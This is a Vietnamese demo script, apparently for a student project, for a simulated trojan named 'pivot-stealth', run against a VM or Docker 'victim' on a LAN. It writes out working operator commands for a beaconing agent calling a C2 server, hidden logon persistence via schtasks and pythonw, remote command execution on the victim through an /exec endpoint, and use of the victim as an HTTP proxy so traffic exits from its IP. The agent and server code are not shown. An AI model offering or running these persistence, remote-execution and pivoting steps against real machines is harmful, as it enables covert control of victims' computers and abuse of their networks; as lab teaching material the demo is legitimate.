# Kịch bản demo — giả lập trojan `pivot-stealth`

**Mô hình:** Server = máy điều khiển (vai kẻ tấn công, `192.168.1.19`: C2 18443, proxy 18081). Victim = Windows 10 VM / laptop (hoặc container Docker nếu chỉ có 1 máy). Agent chỉ **gọi ra** C2, không listen cổng nào, không cần IP công khai.

## Chuẩn bị

```bash
# Máy server
cd pivot-stealth && python3 server.py        # in ra LAN IP + lệnh dùng thử
# (server Windows: mở firewall TCP 18443,18081 — hoặc đã Allow lần chạy đầu)
```

```bat
:: Máy victim (Windows) — chép thư mục vào C:\pivot, cần Python 3 (py)
cd C:\pivot
py agent.py
```

Không có VM Windows thì dùng container làm victim giả:

```bash
docker run -d --name pivot-client --restart unless-stopped \
  -e SERVER_URL=http://192.168.1.19:18443/ -v "$PWD:/app:ro" \
  python:3.12-slim python -u /app/agent.py
```

## Bước 1 — "Trojan gọi về nhà"

`py agent.py` trên victim → client in `[OK - HTTP] Đã gửi #1 | Buffer trên Server: 1`; server in:

```
[MỚI] Tạo session mới | Token: LAPTOP-TOKEN-999 | IP: 192.168.1.x
```

Nói: agent chỉ là client HTTP, gọi ra server mỗi ~1s, nên nằm sau NAT/4G vẫn kết nối được.

## Bước 2 — "Tồn tại qua đăng nhập lại" (autostart)

```bat
schtasks /create /tn "PivotAgent" /tr "pythonw C:\pivot\agent.py" /sc onlogon /f
```

Logoff → login lại → server lại hiện `[MỚI] ...`. `pythonw` không mở cửa sổ (Task Manager → `pythonw.exe`; `netstat -ano | findstr 18443` thấy ESTABLISHED tới `192.168.1.19:18443`).

Dọn: `schtasks /delete /tn "PivotAgent" /f`

## Bước 3 — "Mất mạng thì tự nối lại"

Tắt WiFi / `ipconfig /release` trên VM → client in `[MẤT MẠNG] Kết nối C2 bị đứt (...), thử lại sau 1.0s...`; bật lại → về `[OK - HTTP]` ngay, không cần khởi động lại.

## Bước 4 — "Điều khiển từ xa" (lệnh chạy trên victim)

Trên server:

```bash
curl -s -G "http://192.168.1.19:18443/exec" \
  --data-urlencode "token=LAPTOP-TOKEN-999" \
  --data-urlencode "cmd=whoami & hostname & ipconfig"
```

```bat
:: một số lệnh diễn đạt ý "kiểm soát máy"
cmd=dir C:\Users
cmd=systeminfo | findstr /B /C:"OS Name" /C:"System Model"
```

Kết quả trả về là output thật từ victim (whoami → `desktop-xxxx\victim`), không phải server. Token sai → 404. Lệnh chạy bằng quyền tài khoản đang chạy agent, timeout 20s.

## Bước 5 — "Mượn mạng victim ra Internet" (trọng tâm đồ án)

Từ server:

```bash
curl -x http://192.168.1.19:18081 https://ifconfig.me            # -> 14.165.203.184 (IP mạng của victim)
curl -x http://192.168.1.19:18081 http://example.com/ -o /dev/null -w "%{http_code} %{size_download}\n"   # -> 200 577
```

Chỉ ra log: server `[PROXY] ... GET ... -> chuyen cho agent...`; client `[TASK] ... tải ...` + `[TUNNEL] Mở ifconfig.me:443 (cid=1)`.

Ví dụ khác qua proxy: `curl -x http://192.168.1.19:18081 https://example.com/`; `ssh -o ProxyCommand='nc -X connect -x 192.168.1.19:18081 %h %p' git@github.com`; đặt proxy trình duyệt `192.168.1.19:18081`.

## Bước 6 — "Chứng minh không phải server tự làm"

Dừng victim (`docker stop pivot-client` hoặc kill `pythonw` / `schtasks /end /tn PivotAgent`) → gọi proxy trả **503 Agent chưa kết nối** (hoặc treo 15s rồi **504**) → bật lại victim → 200. Nếu có 2 mạng: VM dùng hotspot 4G → `ifconfig.me` qua proxy ra IP 4G, không phải IP nhà của server.

## Lưu ý khi demo Windows

- Trong PowerShell gọi `curl.exe` (không gọi `curl` — đó là alias `Invoke-WebRequest`).
- `cmd` có dấu `&`/xuống dòng: truyền qua `--data-urlencode`; cửa sổ cmd thấy tiếng Việt lỗi font thì `chcp 65001`.
- Firewall Windows chỉ hỏi Allow ở **server** (đang listen); trên victim outbound mặc định cho qua.
- Token/session hiện tại: 1 client / token `LAPTOP-TOKEN-999`; `PROXY_TOKEN` (mặc định token sorted đầu) là client được proxy và nhận `/exec`.
